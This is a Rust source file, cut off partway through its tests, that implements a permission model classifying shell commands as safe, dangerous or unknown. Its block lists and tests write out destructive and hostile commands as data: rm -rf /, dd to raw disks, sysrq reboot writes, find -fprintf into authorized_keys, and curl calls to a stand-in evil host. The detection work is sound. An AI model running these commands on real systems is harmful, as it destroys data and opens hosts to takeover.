//! Three-layer permission model: rules → heuristic classification → policy.

use regex::Regex;

use super::rules::RuleFile;
use crate::rules::matches_prefix;

/// Approval policy (AskForApproval).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ApprovalPolicy {
    /// Never ask; auto-approve (explicit `permissions.autoMode`, a security key).
    Never,
    /// Ask for dangerous / unknown operations (default).
    #[default]
    Ask,
    /// Ask per-operation class with finer control.
    Granular,
}

/// A permission decision for one operation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Deny,
    Ask,
}

/// Heuristic classification of a command.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Classification {
    Safe,
    Dangerous,
    Unknown,
}

/// What kind of operation is being gated.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PermissionKind {
    Command,
    Network,
    FileSystem,
}

/// The outcome of evaluating one operation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct PermissionVerdict {
    pub decision: Decision,
    pub kind: PermissionKind,
}

/// Session-wide approval override (contract 032 `--no-approve`): when
/// active, operations that would prompt (`ask`) are intercepted (denied)
/// instead — never auto-approved.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct NoApprove(pub bool);

/// Applies the `--no-approve` override to a verdict: would-ask operations
/// become denials; allow / deny verdicts pass through unchanged.
#[must_use]
pub fn apply_no_approve(verdict: PermissionVerdict, no_approve: NoApprove) -> PermissionVerdict {
    if no_approve.0 && verdict.decision == Decision::Ask {
        return PermissionVerdict {
            decision: Decision::Deny,
            kind: verdict.kind,
        };
    }
    verdict
}

impl PermissionVerdict {
    /// The event `permission_kind` string for this verdict.
    #[must_use]
    pub fn permission_kind(&self) -> &'static str {
        match self.kind {
            PermissionKind::Command => "command",
            PermissionKind::Network => "network",
            PermissionKind::FileSystem => "filesystem",
        }
    }
}

/// A permission model holding rules, policy and the session allowlist.
#[derive(Debug, Clone)]
pub struct PermissionModel {
    policy: ApprovalPolicy,
    rules: RuleFile,
    /// Command prefixes appended after user approval (session-scoped).
    allowlist: Vec<String>,
    /// `--no-approve` session override: would-ask operations are denied.
    no_approve: NoApprove,
    dangerous: Vec<Regex>,
    safe: Vec<Regex>,
    network: Vec<Regex>,
}

/// Heuristic dangerous-command patterns (contract 007).
const DANGEROUS_PATTERNS: [&str; 15] = [
    r"^\s*rm\s+-[a-z]*r[a-z]*f",
    r"^\s*dd\s+.*of\s*=\s*/dev/",
    r"^\s*mkfs",
    r"^\s*(shutdown|reboot|poweroff|halt)",
    r"^\s*sudo\s+dd",
    r"^\s*(chmod\s+-R\s+777\s+/|chown\s+-R)",
    r"^\s*(>|>>)\s*/dev/",
    r"^\s*(deluser|userdel)\s",
    r":\(\)",
    r"^\s*(rm\s+(-[a-z]*\s+)*(/|\.|~))",
    r"^\s*(mv|cp)\s+.*\s+/\s*$",
    // Redirection to sensitive targets anywhere in the command, not just at
    // the start (e.g. `echo x > /dev/sda` must not classify as safe). Covers
    // `>`, `>>`, `1>`/`2>` variants, `&>` and no-space redirects, plus the
    // macOS raw-device paths and the kernel-control filesystems (/proc/ /sys/
    // — `echo b > /proc/sysrq-trigger` would hard-reboot the host).
    r"\s*[12]?&?>>?\s*(/dev/(sd|nvme|mem|disk|rdisk)|/etc/|/boot/|/root/|/proc/|/sys/)",
    // Destructive commands run through sudo.
    r"^\s*sudo\s+(rm|shutdown|reboot|poweroff|halt|mkfs|dd|chmod|chown)",
    // A destructive verb run after a shell control operator (`;` `|` `&`
    // newline): the leading-token patterns above cannot see it, so a chained
    // `git status; rm -rf .` is classified dangerous instead of unknown
    // (contract 042). `&&` / `||` are matched as the doubled forms, not as a
    // bare `&` followed by the second character.
    r"(;|\|\|?|&&?|\n)\s*(rm|sudo|dd|mkfs|shutdown|reboot|poweroff|halt|chmod|chown|userdel|deluser)\b",
    // `find` is not unconditionally safe: `-delete` / `-exec` / `-ok` /
    // `-execdir` / `-okdir` are destructive actions and the `-fprint*` / `-fls`
    // family writes to an arbitrary file (contract 042/052). The read-only-flag
    // check runs on the safe side; this pattern flags the destructive forms
    // explicitly.
    r"^\s*find\b.*\s-(delete|exec|ok|execdir|okdir|fprint|fprintf|fprint0|fls)\b",
];

/// Heuristic known-safe command patterns.
const SAFE_PATTERNS: [&str; 5] = [
    // Read-only git verbs are safe with any trailing arguments. The `\b`
    // anchors the subcommand word so a bare prefix can never match part of a
    // longer verb.
    r"^\s*git\s+(status|diff|log|show)\b",
    // Listing git verbs are safe only when bare: `git branch -D main`, `git
    // stash clear`, `git tag -d v1` and `git remote remove origin` carry
    // destructive subcommands and must not be auto-allowed (contract 035).
    r"^\s*git\s+(branch|remote|stash|tag)\s*$",
    // Read-only shell verbs are safe with any trailing arguments. `env` is
    // deliberately absent: it is an arbitrary-command executor (`env rm -rf /`,
    // `env bash -c 'rm -rf /'`) and must not be auto-allowed (contract 052).
    r"^\s*(ls|pwd|echo|cat|head|tail|grep|whoami|date|printenv|true|false)\s",
    r"^\s*(printf|read)\s",
    // `find` is safe only with read-only flags (`-name` / `-type` / `-maxdepth`
    // / `-print` …); destructive actions are demoted by the safe-side guard
    // (contract 042).
    r"^\s*find\b",
];

/// Network egress patterns → `PermissionKind::Network`.
const NETWORK_PATTERNS: [&str; 3] = [
    r"^\s*(curl|wget)\b",
    r"^\s*(nc|netcat|telnet)\b",
    r"^\s*ssh\b",
];

impl Default for PermissionModel {
    fn default() -> Self {
        Self::new(ApprovalPolicy::Ask, RuleFile::default())
    }
}

impl PermissionModel {
    /// Builds a model with the given policy and explicit rules.
    #[must_use]
    pub fn new(policy: ApprovalPolicy, rules: RuleFile) -> Self {
        Self {
            policy,
            rules,
            allowlist: Vec::new(),
            no_approve: NoApprove::default(),
            dangerous: compile(&DANGEROUS_PATTERNS),
            safe: compile(&SAFE_PATTERNS),
            network: compile(&NETWORK_PATTERNS),
        }
    }

    /// Activates the `--no-approve` session override (contract 032):
    /// would-ask operations evaluate to deny for the rest of the session.
    pub fn set_no_approve(&mut self, no_approve: bool) {
        self.no_approve = NoApprove(no_approve);
    }

    /// Evaluates a command through the three layers.
    ///
    /// Deny rules always win; then allow rules / session allowlist; then
    /// heuristic classification; dangerous and unknown default to `ask`.
    /// Under `--no-approve`, would-ask verdicts are intercepted as deny.
    #[must_use]
    pub fn evaluate(&self, command: &str) -> PermissionVerdict {
        let verdict = self.evaluate_raw(command);
        apply_no_approve(verdict, self.no_approve)
    }

    /// Evaluates without the `--no-approve` override (the raw layered
    /// verdict, used when a caller needs to distinguish ask from deny).
    #[must_use]
    pub fn evaluate_raw(&self, command: &str) -> PermissionVerdict {
        // One split per evaluation: every judgement path below reuses the same
        // segment set instead of re-scanning the command (contract 069).
        let segments = split_segments(command);
        // Explicit deny rules win first. A deny prefix also applies at any
        // command boundary (after a control operator), so `git status; rm x`
        // is denied by a `rm` rule rather than routed around it (whole-command
        // discipline on the deny layer, contract 052).
        if self.deny_anywhere(&segments) {
            return PermissionVerdict {
                decision: Decision::Deny,
                kind: kind_of(command, &self.network),
            };
        }
        // Allow rules / the session allowlist are still subject to the
        // whole-command heuristic: a matched prefix that chains destructive
        // work (a control operator, a find write action or a git write
        // parameter) is demoted out of Allow and falls through to the network
        // rules / heuristic below (contract 052).
        if (self.rules.matches_allow(command) || self.allowlist_matches(command))
            && !is_chained_destructive(command, &segments)
        {
            return PermissionVerdict {
                decision: Decision::Allow,
                kind: kind_of(command, &self.network),
            };
        }
        // Network endpoint rules are the production caller for
        // `RuleFile::matches_network` (contract 042): a command that targets a
        // host with an explicit network rule is decided by that rule before
        // the heuristic runs.
        if let Some(endpoint) = network_endpoint(command)
            && let Some(allow) = self.rules.network_decision(endpoint.0.as_str(), endpoint.1)
        {
            return PermissionVerdict {
                decision: if allow {
                    Decision::Allow
                } else {
                    Decision::Deny
                },
                kind: PermissionKind::Network,
            };
        }
        match self.classify_segments(command, &segments) {
            Classification::Safe => PermissionVerdict {
                decision: Decision::Allow,
                kind: kind_of(command, &self.network),
            },
            Classification::Dangerous | Classification::Unknown => {
                let decision = match self.policy {
                    ApprovalPolicy::Never => Decision::Allow,
                    ApprovalPolicy::Ask | ApprovalPolicy::Granular => Decision::Ask,
                };
                PermissionVerdict {
                    decision,
                    kind: kind_of(command, &self.network),
                }
            }
        }
    }

    /// True when an explicit deny prefix matches the command start or any
    /// segment after a shell control operator.
    #[must_use]
    fn deny_anywhere(&self, segments: &[&str]) -> bool {
        segments
            .iter()
            .any(|segment| self.rules.matches_deny(segment))
    }

    /// Classifies a command heuristically.
    #[must_use]
    pub fn classify(&self, command: &str) -> Classification {
        self.classify_segments(command, &split_segments(command))
    }

    /// The heuristic classification with a precomputed segment set (so a
    /// caller that already split the command does not re-split it — contract
    /// 069).
    #[must_use]
    fn classify_segments(&self, command: &str, segments: &[&str]) -> Classification {
        if self.dangerous.iter().any(|re| re.is_match(command)) {
            Classification::Dangerous
        } else if self.is_safe(command, segments) {
            Classification::Safe
        } else {
            Classification::Unknown
        }
    }

    /// True when the whole command is a single known-safe invocation.
    ///
    /// A safe command must not be chained or piped: a shell control operator
    /// (`;` `|` `&` newline `$(` backtick `<(` `>(`) after the safe verb means
    /// the command can do more than the safe pattern describes and is not
    /// trusted (contract 042). `find` with a destructive action and
    /// `git … --output=` (a write parameter on a read-only verb) are likewise
    /// demoted.
    #[must_use]
    fn is_safe(&self, command: &str, segments: &[&str]) -> bool {
        if segments.len() > 1 {
            return false;
        }
        if find_destructive(command) || git_write_flag(command) {
            return false;
        }
        self.safe.iter().any(|re| re.is_match(command))
    }

    /// Appends an approved command prefix to the session allowlist.
    pub fn approve(&mut self, command: &str) {
        let trimmed = command.trim();
        if !trimmed.is_empty() && !self.allowlist_matches(trimmed) {
            self.allowlist.push(trimmed.to_owned());
        }
    }

    /// True when the command matches the session allowlist.
    #[must_use]
    pub fn allowlist_matches(&self, command: &str) -> bool {
        self.allowlist.iter().any(|p| matches_prefix(command, p))
    }

    /// The current session allowlist.
    #[must_use]
    pub fn allowlist(&self) -> &[String] {
        &self.allowlist
    }

    /// The configured policy.
    #[must_use]
    pub fn policy(&self) -> ApprovalPolicy {
        self.policy
    }

    /// Whether the `--no-approve` session override is active.
    #[must_use]
    pub fn no_approve(&self) -> bool {
        self.no_approve.0
    }

    /// The explicit rules.
    #[must_use]
    pub fn rules(&self) -> &RuleFile {
        &self.rules
    }
}

fn compile(patterns: &[&str]) -> Vec<Regex> {
    patterns
        .iter()
        .map(|p| Regex::new(p).expect("static pattern compiles"))
        .collect()
}

fn kind_of(command: &str, network: &[Regex]) -> PermissionKind {
    if network.iter().any(|re| re.is_match(command)) {
        PermissionKind::Network
    } else {
        PermissionKind::Command
    }
}

/// True when the command contains a shell control operator that can chain a
/// second command (`;` `|` `&` newline command substitution or backtick).
/// Kept as a standalone probe for tests; production judgement paths consume
/// the precomputed segment set instead of re-splitting (contract 069).
///
/// A "safe" verb followed by such an operator can execute destructive work, so
/// the whole command is not safe (contract 042). Redirections (`>` `>>`) are
/// deliberately excluded: they are classified separately by the dangerous
/// sensitive-target patterns, so `echo x > /dev/null` stays safe.
///
/// Operators inside single/double quotes are data (`grep ';' /etc/passwd`)
/// and never split the command (contract 052).
#[cfg(test)]
#[must_use]
fn contains_control_operator(command: &str) -> bool {
    split_segments(command).len() > 1
}

/// True when the whole command chains destructive work after an allowed
/// prefix — a control operator, a `find` write action or a `git` write
/// parameter. A matched allow rule / allowlist entry cannot auto-allow such a
/// command (contract 052). The segment set is precomputed by the caller so no
/// judgement path re-splits the command (contract 069).
#[must_use]
fn is_chained_destructive(command: &str, segments: &[&str]) -> bool {
    segments.len() > 1 || find_destructive(command) || git_write_flag(command)
}

/// True when `bytes[i]` begins a shell control operator (`;` `|` `&` newline
/// backtick, the two-byte `$(` command substitution, or the process
/// substitutions `<(` / `>(`). A `<` / `>` begins a process substitution only
/// when the byte immediately after is `(` with no whitespace; a redirect
/// (`> file`, `2> file`, `> (x)`) is not an operator and never splits.
#[must_use]
fn is_control_byte(bytes: &[u8], i: usize) -> bool {
    match bytes[i] {
        b';' | b'|' | b'&' | b'\n' | b'`' => true,
        b'$' | b'<' | b'>' => bytes.get(i + 1) == Some(&b'('),
        _ => false,
    }
}

/// True when `bytes[i]` begins a command substitution (`$(` or a backtick).
/// Inside double quotes these still execute under POSIX shell, so they split
/// even there; inside single quotes they are inert data and never split.
/// `$((` is arithmetic expansion, not command substitution, and never splits.
/// Process substitutions `<(` / `>(` are deliberately NOT included: bash does
/// not execute them inside double quotes (`echo "<(rm -rf /)"` prints a
/// literal), so they stay inert data there (contract 063).
#[must_use]
fn is_command_substitution_byte(bytes: &[u8], i: usize) -> bool {
    match bytes[i] {
        b'`' => true,
        b'$' => bytes.get(i + 1) == Some(&b'(') && bytes.get(i + 2) != Some(&b'('),
        _ => false,
    }
}

/// Splits a command into segments at shell control operators that appear
/// outside quotes (`;` `&&` `||` `|` `&` newline backtick `$(` `<(` `>(`).
/// Quoted operators are data and never split — with one exception: a command
/// substitution (`$(` / backtick) inside DOUBLE quotes still executes under
/// POSIX shell, so it splits there too (contract 061). Process substitutions
/// (`<(` / `>(`) split only outside quotes: bash executes them in bare
/// position but treats them as literals inside double quotes (contract 063).
/// Single quotes stay inert: `'$(rm -rf /)'` is data. The first segment is the
/// command start; segments after an operator are separately-addressable
/// commands.
#[must_use]
fn split_segments(command: &str) -> Vec<&str> {
    let bytes = command.as_bytes();
    let mut segments = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    while i < bytes.len() {
        let byte = bytes[i];
        if escaped {
            escaped = false;
        } else if byte == b'\\' && !in_single {
            escaped = true;
        } else if byte == b'\'' && !in_double {
            in_single = !in_single;
        } else if byte == b'"' && !in_single {
            in_double = !in_double;
        } else if !in_single
            && (if in_double {
                // Inside double quotes only command substitution executes;
                // bare `;` `|` `&` newline stay literal data.
                is_command_substitution_byte(bytes, i)
            } else {
                is_control_byte(bytes, i)
            })
        {
            segments.push(&command[start..i]);
            if byte == b'$' || byte == b'<' || byte == b'>' {
                // `$(` / `<(` / `>(` are two-byte operators; consume the `(`
                // as part of the operator so the next segment starts at the
                // embedded command, not at the parenthesis.
                i += 1;
            }
            start = i + 1;
        }
        i += 1;
    }
    segments.push(&command[start..]);
    segments
}

/// The `find` action flags that write or execute and therefore demote a find
/// command out of the safe set (contract 042/052). `-fprint`/`-fprintf`/
/// `-fprint0`/`-fls` write the matched paths to an arbitrary file and are
/// as destructive as `-exec`.
const FIND_DESTRUCTIVE_FLAGS: [&str; 9] = [
    "-delete", "-exec", "-ok", "-execdir", "-okdir", "-fprint", "-fprintf", "-fprint0", "-fls",
];

/// True when a `find` command carries a destructive action flag
/// (`-delete` / `-exec` / `-ok` / `-execdir` / `-okdir` / the `-fprint*`
/// write family). Only read-only find usage is auto-allowed (contract 042).
#[must_use]
fn find_destructive(command: &str) -> bool {
    if !command.trim_start().starts_with("find") {
        return false;
    }
    command.split_whitespace().any(|token| {
        FIND_DESTRUCTIVE_FLAGS
            .iter()
            .any(|flag| token.starts_with(flag))
    })
}

/// True when a `git` read-only verb carries a write parameter (`--output=FILE`
/// attached or `--output FILE` space-separated), which writes a file and must
/// not be auto-allowed (contract 042/052).
#[must_use]
fn git_write_flag(command: &str) -> bool {
    let trimmed = command.trim_start();
    if trimmed != "git" && !trimmed.starts_with("git ") {
        return false;
    }
    let tokens: Vec<&str> = trimmed.split_whitespace().collect();
    for (index, token) in tokens.iter().enumerate() {
        if token.starts_with("--output=") {
            return true;
        }
        if *token == "--output" && tokens.get(index + 1).is_some() {
            return true;
        }
    }
    false
}

/// Extracts a host (and optional port) from a network command's destination
/// token, for `curl` / `wget` / `ssh` / `nc` / `netcat` / `telnet`. The verb
/// is recognized at any token position by basename, so an absolute path
/// (`/usr/bin/curl …`) or an `env curl …` prefix cannot bypass a network rule
/// (contract 052). Returns `None` when no endpoint is recognizable, so a
/// command the extractor cannot parse falls through to the heuristic verdict.
#[must_use]
fn network_endpoint(command: &str) -> Option<(String, Option<u16>)> {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let verb_index = tokens.iter().position(|token| {
        let verb = token.rsplit('/').next().unwrap_or(token);
        matches!(verb, "curl" | "wget" | "ssh" | "nc" | "netcat" | "telnet")
    })?;
    for token in &tokens[verb_index + 1..] {
        if token.starts_with('-') {
            continue;
        }
        let token = token
            .trim_start_matches("https://")
            .trim_start_matches("http://");
        // A `user@host` form (ssh/scp) keeps the host after the last `@`, and a
        // URL path / query / fragment is not part of the host.
        let host_and_port = token.rsplit_once('@').map_or(token, |(_, host)| host);
        let host_and_port = host_and_port
            .split(['/', '?', '#'])
            .next()
            .unwrap_or(host_and_port);
        let (host, port) = match host_and_port.split_once(':') {
            Some((h, p)) => (h, p.parse::<u16>().ok()),
            None => (host_and_port, None),
        };
        if (host.contains('.') || host == "localhost") && !host.is_empty() {
            return Some((host.to_owned(), port));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use crate::rules::RuleFile;

    use super::{
        ApprovalPolicy, Classification, Decision, PermissionKind, PermissionModel,
        contains_control_operator, split_segments,
    };

    fn model() -> PermissionModel {
        PermissionModel::new(ApprovalPolicy::Ask, RuleFile::default())
    }

    #[test]
    fn test_no_approve_intercepts_ask() {
        // --no-approve intercepts would-ask operations as deny (contract
        // 032): never prompted, never auto-approved.
        let mut model = model();
        assert_eq!(model.evaluate("rm -rf /").decision, Decision::Ask);
        model.set_no_approve(true);
        assert!(model.no_approve());
        assert_eq!(model.evaluate("rm -rf /").decision, Decision::Deny);
        // Allow verdicts pass through unchanged.
        assert_eq!(model.evaluate("git status").decision, Decision::Allow);
        // The raw verdict still distinguishes ask for callers that need it.
        assert_eq!(model.evaluate_raw("rm -rf /").decision, Decision::Ask);
    }

    #[test]
    fn test_dangerous_ops_default_ask() {
        let model = model();
        let verdict = model.evaluate("rm -rf /");
        assert_eq!(verdict.decision, Decision::Ask);
        // The event stream carries a permission_request for ask decisions.
        assert_eq!(verdict.permission_kind(), "command");
    }

    #[test]
    fn test_allow_rule_passes() {
        let rules = RuleFile {
            allow: vec!["git status".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("git status --short").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_deny_rule_blocks() {
        let rules = RuleFile {
            deny: vec!["curl".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl -s https://evil").decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_dangerous_command_heuristic() {
        let model = model();
        assert_eq!(
            model.classify("sudo dd of=/dev/sda"),
            Classification::Dangerous
        );
        assert_eq!(
            model.evaluate("sudo dd of=/dev/sda").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_unknown_command_classified() {
        let model = model();
        assert_eq!(
            model.classify("some-unknown-tool --flag"),
            Classification::Unknown
        );
        // Unknown enters approval rather than being allowed directly.
        assert_eq!(
            model.evaluate("some-unknown-tool --flag").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_approval_appends_allow_prefix() {
        let mut model = model();
        assert_eq!(model.evaluate("npm install lodash").decision, Decision::Ask);
        model.approve("npm install");
        assert_eq!(
            model.evaluate("npm install lodash").decision,
            Decision::Allow
        );
        assert_eq!(model.allowlist(), &["npm install".to_owned()]);
    }

    #[test]
    fn test_network_kind_detected() {
        let model = model();
        let verdict = model.evaluate("curl https://example.com");
        assert_eq!(verdict.kind, PermissionKind::Network);
        assert_eq!(verdict.permission_kind(), "network");
    }

    #[test]
    fn test_safe_command_allowed() {
        let model = model();
        assert_eq!(model.evaluate("git status").decision, Decision::Allow);
        assert_eq!(model.evaluate("ls -la").decision, Decision::Allow);
    }
    #[test]
    fn test_redirect_to_device_dangerous() {
        let model = model();
        // A "safe" verb with a redirect to a block device must not be auto-allowed.
        assert_eq!(
            model.classify("echo 1 > /dev/sda"),
            Classification::Dangerous
        );
        assert_eq!(model.evaluate("echo 1 > /dev/sda").decision, Decision::Ask);
        assert_eq!(
            model.evaluate("cat /dev/zero > /dev/nvme0n1").decision,
            Decision::Ask
        );
    }
    #[test]
    fn test_redirect_variants_dangerous() {
        let model = model();
        // Append, no-space and `&>` redirects previously bypassed the pattern.
        for command in [
            "echo 1 >> /dev/sda",
            "echo x>/dev/sda",
            "echo x >> /dev/sda",
            "echo 1 2>>/dev/sda",
            "echo x &>/dev/sda",
            "echo 1 > /dev/rdisk0",
            "echo hi >/etc/shadow",
            "printf x > /boot/efi",
            "sudo echo 1 > /dev/sda",
        ] {
            assert_eq!(
                model.classify(command),
                Classification::Dangerous,
                "{command:?} must not classify safe"
            );
            assert_eq!(model.evaluate(command).decision, Decision::Ask);
        }
        // /dev/null is not a sensitive target and stays safe.
        assert_eq!(
            model.evaluate("echo x > /dev/null").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_sudo_destructive_dangerous() {
        let model = model();
        assert_eq!(model.classify("sudo rm -rf /"), Classification::Dangerous);
        assert_eq!(model.evaluate("sudo rm -rf /").decision, Decision::Ask);
        assert_eq!(
            model.evaluate("sudo shutdown -h now").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_git_destructive_subcommand_not_allowed() {
        // Destructive git subcommands must never be auto-allowed by the git
        // whitelist (contract 035): the read-only list is word-anchored and
        // the listing verbs require a bare command.
        let model = model();
        for command in [
            "git stash clear",
            "git branch -D main",
            "git tag -d v1",
            "git remote remove origin",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_git_readonly_subcommands_allowed() {
        let model = model();
        for command in [
            "git status",
            "git log --oneline",
            "git diff HEAD~1",
            "git show HEAD",
        ] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays read-only"
            );
        }
    }

    #[test]
    fn test_git_bare_command_not_misclassified() {
        // A bare listing verb stays safe (not deny, not dangerous).
        let model = model();
        for command in ["git branch", "git tag"] {
            assert_ne!(
                model.evaluate(command).decision,
                Decision::Deny,
                "{command:?} is not denied"
            );
            assert_ne!(
                model.classify(command),
                Classification::Dangerous,
                "{command:?} is not dangerous"
            );
        }
    }

    #[test]
    fn test_safe_prefix_followed_by_control_operator_blocked() {
        // A "safe" verb chained to a destructive command must not auto-allow
        // (contract 042): the whole command is not a single safe invocation.
        let model = model();
        for command in [
            "echo hi; rm -rf /",
            "git status; rm -rf .",
            "git status\nrm -rf /",
            "ls -la | sudo dd of=/dev/sda",
            "cat /etc/passwd && sudo shutdown now",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_pure_safe_commands_still_allowed() {
        // A single read-only command with no control operator stays allowed.
        let model = model();
        for command in ["ls -la", "echo hi", "git status", "cat file.txt"] {
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} remains safe"
            );
        }
    }

    #[test]
    fn test_find_delete_not_allowed() {
        // `find` with a destructive action is never auto-allowed (contract 042).
        let model = model();
        for command in ["find . -delete", "find / -name '*.log' -exec rm {} \\;"] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_find_readonly_usage_allowed() {
        // Read-only find flags stay safe.
        let model = model();
        assert_eq!(
            model
                .evaluate("find . -name '*.rs' -type f -print")
                .decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_git_diff_output_not_allowed() {
        // A write parameter (`--output=`) on a read-only git verb is not safe
        // (contract 042): the file it writes could be anywhere.
        let model = model();
        for command in [
            "git diff --output=~/.shadow/todo.json",
            "git log -p --output=src/lib.rs",
        ] {
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not be auto-allowed (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_network_rule_decides_network_command() {
        // A network endpoint rule is the production caller for
        // `RuleFile::matches_network` / `network_decision` (contract 042): a
        // curl to a denied host is denied before the heuristic runs.
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("curl https://evil.example.com/x").decision,
            Decision::Deny
        );
        // A host without a rule falls through to the heuristic (ask).
        assert_eq!(
            model.evaluate("curl https://ok.example.com/x").decision,
            Decision::Ask
        );
    }

    #[test]
    fn test_env_wrapped_rm_not_safe() {
        // `env` is an arbitrary-command executor and must not classify the
        // wrapped destructive command as safe (contract 052).
        let model = model();
        for command in ["env rm -rf /", "env bash -c 'rm -rf /'"] {
            assert_ne!(
                model.classify(command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_readonly_env_removed_safe_unchanged() {
        // Removing `env` from the safe set leaves plain read-only verbs safe.
        let model = model();
        for command in ["ls -la /tmp", "cat /etc/hostname"] {
            assert_eq!(
                model.classify(command),
                Classification::Safe,
                "{command:?} stays safe"
            );
            assert_eq!(
                model.evaluate(command).decision,
                Decision::Allow,
                "{command:?} stays allowed"
            );
        }
    }

    #[test]
    fn test_approved_prefix_chained_rm_blocked() {
        // An allowlisted prefix (`npm install`) is demoted out of Allow when
        // the command chains destructive work after it (contract 052).
        let mut model = model();
        model.approve("npm install");
        assert!(model.allowlist_matches("npm install lodash && rm -rf /"));
        let decision = model.evaluate("npm install lodash && rm -rf /").decision;
        assert!(
            decision != Decision::Allow,
            "chained command must not auto-allow (got {decision:?})"
        );
        // A benign use of the same prefix still passes.
        assert_eq!(
            model.evaluate("npm install lodash").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_deny_rule_survives_prefix_chain() {
        // A deny prefix applies at any command boundary: `rm` after `;` is
        // still denied (contract 052).
        let rules = RuleFile {
            deny: vec!["rm".to_owned()],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model.evaluate("git status; rm -rf /tmp/x").decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_proc_sysrq_write_not_safe() {
        // Kernel-control filesystems (/proc/ /sys/) are sensitive redirect
        // targets (contract 052).
        let model = model();
        for command in [
            "echo b > /proc/sysrq-trigger",
            "echo 1 > /proc/sys/vm/drop_caches",
            "echo x > /sys/class/rtc/rtc0/wakealarm",
        ] {
            assert_ne!(
                model.classify(command),
                Classification::Safe,
                "{command:?} must not classify safe"
            );
            let decision = model.evaluate(command).decision;
            assert!(
                decision != Decision::Allow,
                "{command:?} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_benign_redirect_unchanged() {
        // A redirect to a plain temp file stays safe.
        let model = model();
        assert_eq!(
            model.classify("echo x > /tmp/out.txt"),
            Classification::Safe
        );
        assert_eq!(
            model.evaluate("echo x > /tmp/out.txt").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_absolute_path_verb_hits_network_deny() {
        // An absolute-path network verb is recognized at any position and the
        // deny rule wins (contract 052).
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        assert_eq!(
            model
                .evaluate("/usr/bin/curl https://evil.example.com/x")
                .decision,
            Decision::Deny
        );
    }

    #[test]
    fn test_env_prefix_curl_network_denied() {
        // `env curl` must not be auto-allowed and is caught by the network
        // deny rule (contract 052).
        let rules = RuleFile {
            network: vec![crate::rules::NetworkRule {
                allow: false,
                host: "evil.example.com".to_owned(),
                port: None,
            }],
            ..RuleFile::default()
        };
        let model = PermissionModel::new(ApprovalPolicy::Ask, rules);
        let decision = model
            .evaluate("env curl https://evil.example.com/x")
            .decision;
        assert!(
            decision != Decision::Allow,
            "env-wrapped curl must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_all_find_destructive_flags_demoted() {
        // Every write/execute find flag demotes the command out of safe
        // (contract 052).
        let model = model();
        let flags = [
            "-delete", "-exec", "-ok", "-execdir", "-okdir", "-fprint", "-fprintf", "-fprint0",
            "-fls",
        ];
        for flag in flags {
            let command = format!("find /etc -name '*.conf' {flag} /tmp/out");
            assert_ne!(
                model.classify(&command),
                Classification::Safe,
                "find {flag} must not classify safe"
            );
            let decision = model.evaluate(&command).decision;
            assert!(
                decision != Decision::Allow,
                "find {flag} must not auto-allow (got {decision:?})"
            );
        }
    }

    #[test]
    fn test_find_fprintf_write_demoted() {
        // The real-world `-fprintf` arbitrary-file-write form is demoted.
        let model = model();
        let decision = model
            .evaluate("find /etc -name passwd -fprintf /root/.ssh/authorized_keys '%p\\n'")
            .decision;
        assert!(
            decision != Decision::Allow,
            "find -fprintf must not auto-allow (got {decision:?})"
        );
    }

    #[test]
    fn test_find_readonly_unchanged() {
        // Read-only find stays allowed.
        let model = model();
        assert_eq!(
            model.classify("find /tmp -name '*.log'"),
            Classification::Safe
        );
        assert_eq!(
            model.evaluate("find /tmp -name '*.log'").decision,
            Decision::Allow
        );
    }

    #[test]
    fn test_git_output_space_form_demoted() {
        // `--output <file>` (space-separated) is a write parameter and is
        // demoted (contract 052).
        let model = model();
        let decision = model
